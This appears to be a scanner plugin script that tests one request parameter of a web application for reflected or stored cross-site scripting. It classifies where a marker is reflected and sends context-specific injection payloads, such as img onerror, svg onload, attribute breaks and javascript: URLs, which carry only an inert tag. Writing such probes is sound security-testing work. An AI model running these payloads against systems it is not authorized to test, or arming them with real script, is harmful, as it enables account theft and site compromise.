// Reflection context probe: locates where the value lands (HTML text, attribute quote, tag,
// script, style, URL, JSON), derives only the forms for that context and reports what survived
// raw. base_input: point=<id>, optional read-point=<id> and read-value=<id> for a stored value
// read through requests[0] (a second-session request), allow-write=1. Verdict: confirmed,
// not_shown or open.
fn queue_requests(target, wordlists) {
    let lines = atk_lines(target.base_input);
    let req0 = atk_apply_hdrs(target.req, lines);
    let method = atk_req_method(req0);
    if method == "DELETE" { throw "client-probe: DELETE is never sent"; }
    if !atk_read_ok(req0, lines) && !atk_has(lines, "allow-write") {
        throw "client-probe: " + method + " changes state; add allow-write=1";
    }
    let point = atk_point(req0, lines);
    let value = atk_point_value(req0, point);
    if value == () { throw "client-probe: point " + point + " has no value"; }
    if point != "" && atk_whole_doc(value) {
        print(json_encode(#{ verdict: "open", reason: "point " + point + " is the whole GraphQL document; pick an argument point from fuzz-params list (ids like ...>graphql:/field/arg)", sent: 0, unsent: [], next: atk_next("fuzz-params", "list") }));
        return;
    }
    let read_req = if target.reqs.len() > 0 { target.reqs[0] } else { "" };
    let read_point = atk_opt(lines, "read-point", "");
    let read_value = atk_opt(lines, "read-value", "");
    let max = 30;
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, max_retries_per_request: 0, timeout: 40 });
    engine.set_state("sent", 0);
    let unsent = [];

    let tag = atk_word(8);
    let marker = tag + "q";
    let b1 = atk_send(engine, req0, "baseline");
    let b2 = atk_send(engine, req0, "baseline");
    if b1.status == 0 || b2.status == 0 { return finish(engine, "open", "no response from the endpoint", [], 30); }
    if atk_block(http_body(b1.response)) { return finish(engine, "open", "baseline is a filter block page", [], 30); }
    if !atk_same(b1, b2, "", "") { return finish(engine, "open", "baseline differs between two identical requests", [], 30); }
    let m = atk_send(engine, http_insert(req0, point, marker), "marker");
    let body = http_body(m.response);
    let at = body.index_of(marker);
    let context = "absent";
    if at >= 0 {
        context = classify(body, at, marker);
    }
    let forms = [];
    if context == "html_text" {
        forms = [["img", "<img src=x onerror=" + tag + ">"], ["svg", "<svg onload=" + tag + ">"], ["tag", "<b>" + tag + "</b>"]];
    } else if context == "attr_double" {
        forms = [["break", "\" onmouseover=" + tag + " x=\""], ["gt", "\"><img src=x onerror=" + tag + ">"]];
    } else if context == "attr_single" {
        forms = [["break", "' onmouseover=" + tag + " x='"], ["gt", "'><img src=x onerror=" + tag + ">"]];
    } else if context == "script" {
        forms = [["tag", "</script><img src=x onerror=" + tag + ">"], ["break", "\";" + tag + ";//"]];
    } else if context == "style" {
        forms = [["break", "</style><img src=x onerror=" + tag + ">"]];
    } else if context == "url" {
        forms = [["js", "javascript:" + tag], ["quote", "\" onmouseover=" + tag + " x=\""]];
    } else if context == "json" {
        forms = [["break", "\" , \"x\":\"" + tag + "\""], ["html", "</script><img src=x onerror=" + tag + ">"]];
    } else {
        // The value is absent; still try a harmless markup form (it may reach a stored sink).
        forms = [["stored", tag + " <img src=x onerror=" + tag + ">"]];
    }
    let confirmed = [];
    for f in forms {
        if !atk_budget(engine, max) { unsent.push(f[0]); continue; }
        let payload = if f[0] == "stored" { f[1] } else { f[1] };
        let r1 = atk_send(engine, http_insert(req0, point, payload), "form " + f[0]);
        let r2 = atk_send(engine, http_insert(req0, point, payload), "form " + f[0] + " confirm");
        if r1.status == 0 || r2.status == 0 || !atk_same(r1, r2, payload, value) { continue; }
        if atk_block(http_body(r1.response)) { continue; }
        let survived = survives(context, http_body(r1.response), payload, tag);
        if survived {
            confirmed.push(#{ form: f[0], payload: payload, evidence: atk_short(http_body(r1.response), 160) });
        }
        if read_req != "" && f[0] != "stored" && read_point != "" {
            // Stored value read through another session: write first, then read.
            let rr = http_insert(read_req, read_point, if read_value != "" { read_value } else { value });
            let rd = atk_send(engine, rr, "reader");
            if rd.status < 400 && survives("html_text", http_body(rd.response), payload, tag) {
                confirmed.push(#{ form: "stored_" + f[0], payload: payload, evidence: atk_short(http_body(rd.response), 160) });
            }
        }
        if confirmed.len() > 0 { break; }
    }
    if confirmed.len() > 0 {
        return finish(engine, "confirmed", "raw markup survived in context " + context, confirmed, 30);
    }
    let verdict = if context == "absent" { "open" } else { "not_shown" };
    let reason = if context == "absent" { "the marker is not reflected and no stored reader was given" } else { "every form for context " + context + " was escaped or removed" };
    finish(engine, verdict, reason, [], 30);
}

fn handle_response(req, interesting) {}

fn classify(body, at, marker) {
    let before = body.sub_string(0, at);
    if regex_is_match("(?is)<script[^>]*>[^<]*$", before) { return "script" }
    if regex_is_match("(?is)<style[^>]*>[^<]*$", before) { return "style" }
    if regex_is_match("(?is)<[^>]*=\"[^\"]*$", before) { return "attr_double" }
    if regex_is_match("(?is)<[^>]*='[^']*$", before) { return "attr_single" }
    if regex_is_match("(?is)<[a-zA-Z][^>]*$", before) { return "tag" }
    if regex_is_match("(?is)(href|src|action)=[\"'][^\"']*$", before) { return "url" }
    if regex_is_match("(?s)[\"'][^\"'{}]*$", before) && regex_is_match("(?s)^[^\"'<>]*[\"']\\s*[,:}]", body.sub_string(at + marker.len(), if body.len() - at - marker.len() > 40 { 40 } else { body.len() - at - marker.len() })) { return "json" }
    "html_text"
}

fn survives(context, body, payload, tag) {
    if context == "html_text" || context == "stored" {
        return body.contains(payload) || (payload.contains("<img") && regex_is_match("(?i)<img[^>]+onerror=", body));
    }
    if context == "script" {
        // A JSON-encoded value inside a script escapes its quotes; require a tag break.
        return body.contains("</script><img");
    }
    if context == "json" {
        return body.contains("</script><img") || body.contains("\"x\":\"" + tag);
    }
    if context == "attr_double" {
        return body.contains("\" onmouseover=" + tag) || body.contains("\"><img");
    }
    if context == "attr_single" {
        return body.contains("' onmouseover=" + tag) || body.contains("'><img");
    }
    if context == "style" {
        return body.contains("</style><img");
    }
    if context == "tag" {
        return body.contains(payload) || regex_is_match("(?i)<img[^>]+onerror=", body);
    }
    if context == "url" {
        return body.contains("javascript:" + tag) || body.contains("\" onmouseover=" + tag) || body.contains("\"><img");
    }
    body.contains(payload)
}

fn finish(engine, verdict, reason, confirmed, max) {
    let next = atk_next("fuzz-params", "list");
    print(json_encode(#{
        verdict: verdict, reason: reason, confirmed: confirmed, sent: engine.state("sent"),
        max_sent: max, unsent: [], next: next
    }));
    print(json_encode(#{
        verdict: verdict, reason: atk_short(reason, 28), sent: engine.state("sent"),
        unsent: [], next: next
    }));
}
